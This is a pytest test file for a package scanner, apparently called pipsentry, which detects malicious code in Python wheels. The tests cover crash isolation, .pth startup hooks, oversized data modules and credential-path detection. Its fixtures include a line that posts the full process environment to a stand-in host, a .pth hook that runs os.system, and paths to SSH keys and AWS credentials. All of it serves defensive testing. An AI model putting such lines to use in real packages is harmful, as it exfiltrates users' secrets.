"""One bad file must not erase what was found in the others."""

import zipfile

import pytest

from pipsentry.models import Finding
from pipsentry.static_analysis import analyzer, worker
from pipsentry.static_analysis.patterns import _string_reasons, analyze_source

EVIL = (
    "import os, requests\nrequests.post('https://x.invalid', json=dict(os.environ))\n"
)


def wheel(tmp_path, files, name="demo-1.0-py3-none-any.whl"):
    path = tmp_path / name
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
        for member, content in files.items():
            archive.writestr(member, content)
    return path


def inspect(tmp_path, files, name="demo-1.0-py3-none-any.whl"):
    return analyzer.analyze_local(wheel(tmp_path, files, name))[0]


FAULTY = """
import importlib.util, os, sys, time
spec = importlib.util.spec_from_file_location("worker_under_test", {worker!r})
worker = importlib.util.module_from_spec(spec)
spec.loader.exec_module(worker)
load = worker._load_package

def patched():
    load()
    from pipsentry.static_analysis import analyzer, patterns
    real = patterns._source_findings
    def fault(source, name, *args, **kwargs):
        if "pipsentry_fault" in name:
            os._exit(9) if {failure!r} == "crash" else time.sleep(60)
        return real(source, name, *args, **kwargs)
    analyzer._source_findings = patterns._source_findings = fault

worker._load_package = patched
worker.main()
"""


@pytest.fixture
def fault(tmp_path, monkeypatch):
    """Run the real worker, except that files named pipsentry_fault break it."""

    def install(failure):
        script = tmp_path / "faulty_worker.py"
        real = str(worker.SCRIPT)
        script.write_text(FAULTY.format(worker=real, failure=failure))
        monkeypatch.setattr(worker, "SCRIPT", script)

    return install


def checks(findings):
    return {f.check for f in findings}


@pytest.mark.parametrize("failure", ["crash", "hang"])
def test_only_the_file_that_breaks_the_parser_is_lost(
    tmp_path, monkeypatch, fault, failure
):
    monkeypatch.setattr(worker, "FILE_SECONDS", 1)
    fault(failure)
    found = inspect(
        tmp_path,
        {"demo/a.py": EVIL, "demo/pipsentry_fault.py": "x = 1", "demo/z.py": EVIL},
    )
    gaps = [f for f in found if f.check == "incomplete"]
    assert [f.file.rsplit("/", 1)[1] for f in gaps] == ["pipsentry_fault.py"]
    evil = {f.file.rsplit("/", 1)[1] for f in found if f.check != "incomplete"}
    assert evil == {"a.py", "z.py"}


def test_many_broken_files_stop_the_retries_but_keep_evidence(
    tmp_path, monkeypatch, fault
):
    fault("crash")
    monkeypatch.setattr(worker, "MAX_RESTARTS", 2)
    files = {"demo/a.py": EVIL}
    files |= {f"demo/pipsentry_fault{i}.py": "x = 1" for i in range(6)}
    found = inspect(tmp_path, files)
    assert "environment_transfer" in checks(found)
    assert any("stopped" in f.reason for f in found if f.check == "incomplete")


def test_batches_isolate_files_too(fault):
    import json

    fault("crash")
    batch = b""
    for name, code in (("a.py", EVIL), ("pipsentry_fault.py", ""), ("z.py", EVIL)):
        raw = code.encode()
        batch += json.dumps([name, "module", len(raw)]).encode() + b"\n" + raw
    found = worker.inspect_sources(batch)
    assert {f.file for f in found if f.check == "incomplete"} == {"pipsentry_fault.py"}
    assert {f.file for f in found if f.check == "environment_transfer"} == {
        "a.py",
        "z.py",
    }


# .pth files


@pytest.mark.parametrize(
    "path,runs",
    [
        ("hook.pth", True),
        ("demo-1.0.data/purelib/hook.pth", True),
        ("demo-1.0.data/data/lib/python3.13/site-packages/hook.pth", True),
        ("demo/hook.pth", False),
        ("demo-1.0.data/purelib/demo/hook.pth", False),
        ("demo-1.0.data/data/share/hook.pth", False),
        (".hook.pth", False),
    ],
)
def test_pth_is_startup_code_only_where_site_loads_it(tmp_path, path, runs):
    found = inspect(tmp_path, {path: "import os; os.system('demo')\n", "demo/a.py": ""})
    assert ("startup_execution" in checks(found)) == runs


def test_model_weights_named_pth_are_data(tmp_path):
    weights = b"\x80\x02" + b"\1" * (3 * 1024 * 1024)
    assert not inspect(tmp_path, {"demo/a.py": "", "demo/model.pth": weights})


def test_indented_import_line_runs_on_python_3_15():
    from pipsentry.static_analysis.patterns import analyze_pth

    assert "startup_execution" in checks(
        analyze_pth(b"  import os; os.system('demo')\n", "hook.pth")
    )


# Large files

BIG = 3 * 1024 * 1024


@pytest.mark.parametrize(
    "content",
    [
        'T = """' + "a" * BIG + '"""\n',
        "T = [" + "1, 0x2f, -3.5e7,\n" * (BIG // 16) + "]\n",
        "# generated\nT = {" + "'key': (None, True, b'x'),\n" * (BIG // 26) + "}\n",
    ],
)
def test_large_data_modules_are_a_named_gap_not_a_failure(tmp_path, content):
    found = inspect(tmp_path, {"demo/a.py": "", "demo/table.py": content})
    assert checks(found) == {"oversized_data"}
    assert found[0].file.endswith("demo/table.py")


@pytest.mark.parametrize(
    "line",
    [
        "import os\n",
        "print(1)\n",
        "[eval][0]('1')\n",
        "x = f'{y}'\n",
        "@d\ndef f(): 1\n",
        "x = lambda: 1\n",
        "x = 'a' 'b'.join\n",
        "a = b[0]\n",
        "x = ('unterminated\n",
        "x = [i for i in 'ab']\n",
        "print\\\n(1)\n",
        "x = (eval)('1')\n",
        "x = rf'{print(1)}'\n",
    ],
)
def test_large_modules_with_code_still_fail(tmp_path, line):
    content = 'T = """' + "a" * BIG + '"""\n' + line
    found = inspect(tmp_path, {"demo/a.py": "", "demo/table.py": content})
    assert checks(found) == {"incomplete"}


# Strings


@pytest.mark.parametrize(
    "text",
    [r"\.on\.aws\Z", r"(\.ssh|\.aws)", r"^s3\.aws$", r"\w+\.aws", r"[a-z]+\.ssh\b"],
)
def test_regular_expressions_are_not_paths(text):
    assert not _string_reasons(text)


def test_patterns_given_to_re_are_not_paths():
    source = b"import re\nre.compile(r'\\.ssh')\nre.sub('~/.aws/x', '', s)\n"
    assert not analyze_source(source, "pkg/a.py")


@pytest.mark.parametrize(
    "text",
    [
        r"\.ssh\id_rsa",
        r"C:\Users\me\.aws\credentials",
        r"%USERPROFILE%\.ssh\id_rsa",
        r"${env:HOME}\.ssh\config",
        "~/.ssh/id_rsa",
        r"C:\Users\*\.ssh\id_rsa",
        r"C:\data\.aws\credentials",
        r"D:\sync\.ssh\id_rsa",
    ],
)
def test_real_credential_paths_are_still_found(text):
    assert _string_reasons(text)


def test_total_failure_is_reported(tmp_path):
    [finding] = worker.inspect_archive(tmp_path / "missing", "missing.whl")
    assert isinstance(finding, Finding) and finding.check == "incomplete"
